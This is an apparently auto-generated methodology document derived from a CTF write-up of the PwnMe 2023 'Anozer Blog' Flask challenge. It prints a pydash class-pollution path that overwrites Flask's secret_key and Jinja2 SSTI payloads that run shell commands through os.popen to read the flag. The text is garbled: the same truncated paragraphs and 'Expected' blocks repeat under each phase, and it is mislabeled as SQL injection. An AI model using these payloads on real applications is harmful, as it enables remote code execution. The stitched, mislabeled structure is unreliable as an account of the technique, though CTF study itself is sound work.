# Anozer Blog

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F9E46E83709A0531`
> Repository: siunam321/CTF-Writeups
> Original path: PwnMe-2023-8-bits/Web/Anozer-Blog/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/PwnMe-2023-8-bits/Web/Anozer-Blog/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** PwnMe 2023 8 Bits
**Difficulty:** 

## Description

47 solves / 258 points Difficulty: Medium Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Concept

47 solves / 258 points Difficulty: Medium Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Objective

Reproduce the documented solution for Anozer Blog and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

Home page: In here, we can see this web application is a blog, and it's about pollution! (Prototype pollution? :D) Articles page: In here, we can create a new article, with it's name and content. Register page: Login page: Since this challenge provided the source code, let's read through them! In app.py, we see 2 routes: Those 2 routes are doing login and register stuff. user.py: In this Users class, we can see that all users are stored in a dictionary, which means no SQL injection... So, what's

```bash
┌[siunam♥earth]-(~/ctf/PwnMe-2023-8-bits/Web/Anozer-Blog)-[2023.05.06|22:33:09(HKT)]
└> file another-blog.zip
another-blog.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥earth]-(~/ctf/PwnMe-2023-8-bits/Web/Anozer-Blog)-[2023.05.06|22:33:10(HKT)]
└> unzip another-blog.zip
Archive:  another-blog.zip
   creating: blog_pollution/
  inflating: blog_pollution/app.py
  inflating: blog_pollution/articles.py
 extracting: blog_pollution/config.yaml
  inflating: blog_pollution/docker-compose.yml
  inflating: blog_pollution/Dockerfile
 extracting: blog_pollution/flag.txt
  inflating: blog_pollution/input.css
  inflating: blog_pollution/package-lock.json
 extracting: blog_pollution/package.json
 extracting: blog_pollution/requirements.txt
   creating: blog_pollution/static/
  inflating: blog_pollution/static/style.css
  inflating: blog_pollution/tailwind.config.js
   creating: blog_pollution/templates/
  inflating: blog_pollution/templates/article.html
  inflating: blog_pollution/templates/articles.html
  inflating: blog_pollution/templates/banner.html
  inflating: blog_pollution/templates/head.html
  inflating: blog_pollution/templates/home.html
  inflating: blog_pollution/templates/login.html
  inflating: blog_pollution/templates/register.html
  inflating: blog_pollution/users.py
```

**Expected:** from re import template
from flask import Flask, render_template, render_template_string, request, redirect, session, sessions
from users import Users
from articles import Articles

users = Users()
articles  = Articles()
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
[...]
@app.route("/register", methods=["POST", "GET"])
def register():
    if request.method == 'GET':
        return render_template('register.html')
    username, password = <REDACTED_SECRET>'username'), request.form.get('password')
    if type(username) != str or type(password) != str:
        return render_template("register.html", error="Wtf are you trying bro ?!")
    result = users.create(username, password)
    if result == 1:
        session['user'] = {'username':username, 'seeTemplate': users[username]['seeTemplate']}
        return redirect("/")
    elif result == 0:
        return render_template("register.html", error="User already registered")
    else:
        return render
...
[...]
@app.route('/show_template')
def show_template():
    if 'user' in session and users[session['user']['username']]['restricted'] == False:
        if request.args.get('value') == '1':

### enumeration: Enumeration (command 2)

Home page: In here, we can see this web application is a blog, and it's about pollution! (Prototype pollution? :D) Articles page: In here, we can create a new article, with it's name and content. Register page: Login page: Since this challenge provided the source code, let's read through them! In app.py, we see 2 routes: Those 2 routes are doing login and register stuff. user.py: In this Users class, we can see that all users are stored in a dictionary, which means no SQL injection... So, what's

```py
import hashlib

class Users:

    users = {}

    def __init__(self):
        self.users['admin'] = {'password': None, 'restricted': False, 'seeTemplate':True }

    def create(self, username, password):
        if username in self.users:
            return 0
        self.users[username]= {'password': hashlib.sha256(password.encode()).hexdigest(), 'restricted': True, 'seeTemplate': False}
        return 1
    
    def login(self, username, password):
        if username in self.users and self.users[username]['password'] == hashlib.sha256(password.encode()).hexdigest():
            return True
        return False
    
    def seeTemplate(self, username, value):
        if username in self.users and self.users[username].restricted == False:
            self.users[username].seeTemplate = value

    def __getitem__(self, username):
        if username in self.users:
            return self.users[username]
        return None
```

**Expected:** from re import template
from flask import Flask, render_template, render_template_string, request, redirect, session, sessions
from users import Users
from articles import Articles

users = Users()
articles  = Articles()
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
[...]
@app.route("/register", methods=["POST", "GET"])
def register():
    if request.method == 'GET':
        return render_template('register.html')
    username, password = <REDACTED_SECRET>'username'), request.form.get('password')
    if type(username) != str or type(password) != str:
        return render_template("register.html", error="Wtf are you trying bro ?!")
    result = users.create(username, password)
    if result == 1:
        session['user'] = {'username':username, 'seeTemplate': users[username]['seeTemplate']}
        return redirect("/")
    elif result == 0:
        return render_template("register.html", error="User already registered")
    else:
        return render
...
[...]
@app.route('/show_template')
def show_template():
    if 'user' in session and users[session['user']['username']]['restricted'] == False:
        if request.args.get('value') == '1':

### enumeration: Enumeration (command 3)

Home page: In here, we can see this web application is a blog, and it's about pollution! (Prototype pollution? :D) Articles page: In here, we can create a new article, with it's name and content. Register page: Login page: Since this challenge provided the source code, let's read through them! In app.py, we see 2 routes: Those 2 routes are doing login and register stuff. user.py: In this Users class, we can see that all users are stored in a dictionary, which means no SQL injection... So, what's

```py
@app.route("/articles/")
def render_page(name):
    article_content = articles[name]
    if article_content == None:
        pass
    if 'user' in session and users[session['user']['username']]['seeTemplate'] != False:
        article_content = render_template_string(article_content)
    return render_template('article.html', article={'name':name, 'content':article_content})
```

**Expected:** from re import template
from flask import Flask, render_template, render_template_string, request, redirect, session, sessions
from users import Users
from articles import Articles

users = Users()
articles  = Articles()
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
[...]
@app.route("/register", methods=["POST", "GET"])
def register():
    if request.method == 'GET':
        return render_template('register.html')
    username, password = <REDACTED_SECRET>'username'), request.form.get('password')
    if type(username) != str or type(password) != str:
        return render_template("register.html", error="Wtf are you trying bro ?!")
    result = users.create(username, password)
    if result == 1:
        session['user'] = {'username':username, 'seeTemplate': users[username]['seeTemplate']}
        return redirect("/")
    elif result == 0:
        return render_template("register.html", error="User already registered")
    else:
        return render
...
[...]
@app.route('/show_template')
def show_template():
    if 'user' in session and users[session['user']['username']]['restricted'] == False:
        if request.args.get('value') == '1':

### exploitation: Exploitation

Armed with above information, we can read the flag via: 1. Pollute the Flask's secret key via exploiting Class Pollution in Pydash's set_ method 2. Sign and modify the session cookie to escalate our privilege to the admin user 3. Gain RCE via exploiting SSTI vulnerability in /articles/ route First off, we need to pollute the Flask's secret key. In the /create route, it uses articles object instance's set() method: Let's test it locally: It worked! After some painful debugging, I found this CTF w

```py
#!/usr/bin/env python3
import pydash

secret = <REDACTED_SECRET>'

class Articles:

    def __init__(self):
        self.set('welcome', 'Test of new template system: {%block test%}Block <REDACTED_FLAG>')

    def set(self, article_name, article_content):
        pydash.set_(self, article_name, article_content)
        return True

    def get(self, article_name):
        if hasattr(self, article_name):
            return (self.__dict__[article_name])
        return None
    
    def remove(self, article_name):
        if hasattr(self, article_name):
            delattr(self, article_name)

    def get_all(self):
        return self.__dict__

    def __getitem__(self, article_name):
        return self.get(article_name)

if __name__ == '__main__':
    articles  = Articles()

    name = '__class__.__init__.__globals__.secret'
    content = 'Polluted secret'
    articles.set(name, content)

    print(articles.get_all())
    print(secret)
```

**Expected:** [...]
@app.route("/create", methods=["POST"])
def create_article():
    name, content = request.form.get('name'), request.form.get('content')
    if type(name) != str or type(content) != str or len(name) == 0:
        return redirect('/articles')
    articles.set(name, content)
    return redirect('/articles')
[...]
...
root@2ff4890118ce:/python-docker# python test.py
{'welcome': 'Test of new template system: {%block test%}Block <REDACTED_FLAG>'}
Polluted secret
...
app.secret_key = '(:secret:)'
youShallNotPass = 'no!'
[...]
@app.route('/youShallNotPass')
def index_1():
    print(youShallNotPass)
    print(app.config)
    # print(articles.__class__.__init__.__globals__)
    return redirect('/')
...
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
...
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read() }}

### exploitation: Exploitation (command 2)

Armed with above information, we can read the flag via: 1. Pollute the Flask's secret key via exploiting Class Pollution in Pydash's set_ method 2. Sign and modify the session cookie to escalate our privilege to the admin user 3. Gain RCE via exploiting SSTI vulnerability in /articles/ route First off, we need to pollute the Flask's secret key. In the /create route, it uses articles object instance's set() method: Let's test it locally: It worked! After some painful debugging, I found this CTF w

```py
__class__.__init__.__globals__.__spec__.loader.__init__.__globals__.sys.modules.__main__.app.secret_key
```

**Expected:** [...]
@app.route("/create", methods=["POST"])
def create_article():
    name, content = request.form.get('name'), request.form.get('content')
    if type(name) != str or type(content) != str or len(name) == 0:
        return redirect('/articles')
    articles.set(name, content)
    return redirect('/articles')
[...]
...
root@2ff4890118ce:/python-docker# python test.py
{'welcome': 'Test of new template system: {%block test%}Block <REDACTED_FLAG>'}
Polluted secret
...
app.secret_key = '(:secret:)'
youShallNotPass = 'no!'
[...]
@app.route('/youShallNotPass')
def index_1():
    print(youShallNotPass)
    print(app.config)
    # print(articles.__class__.__init__.__globals__)
    return redirect('/')
...
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
...
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read() }}

### exploitation: Exploitation (command 3)

Armed with above information, we can read the flag via: 1. Pollute the Flask's secret key via exploiting Class Pollution in Pydash's set_ method 2. Sign and modify the session cookie to escalate our privilege to the admin user 3. Gain RCE via exploiting SSTI vulnerability in /articles/ route First off, we need to pollute the Flask's secret key. In the /create route, it uses articles object instance's set() method: Let's test it locally: It worked! After some painful debugging, I found this CTF w

Documented artifact:
{target_ip} - - [07/May/2023 07:59:28] "POST /create HTTP/1.1" 302 -
{target_ip} - - [07/May/2023 07:59:28] "GET /articles HTTP/1.1" 200 -
{target_ip} - - [07/May/2023 07:59:28] "GET /static/style.css HTTP/1.1" 304 -
no!

**Expected:** [...]
@app.route("/create", methods=["POST"])
def create_article():
    name, content = request.form.get('name'), request.form.get('content')
    if type(name) != str or type(content) != str or len(name) == 0:
        return redirect('/articles')
    articles.set(name, content)
    return redirect('/articles')
[...]
...
root@2ff4890118ce:/python-docker# python test.py
{'welcome': 'Test of new template system: {%block test%}Block <REDACTED_FLAG>'}
Polluted secret
...
app.secret_key = '(:secret:)'
youShallNotPass = 'no!'
[...]
@app.route('/youShallNotPass')
def index_1():
    print(youShallNotPass)
    print(app.config)
    # print(articles.__class__.__init__.__globals__)
    return redirect('/')
...
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
...
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read() }}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `PwnMe-2023-8-bits/Web/Anozer-Blog/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/PwnMe-2023-8-bits/Web/Anozer-Blog/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
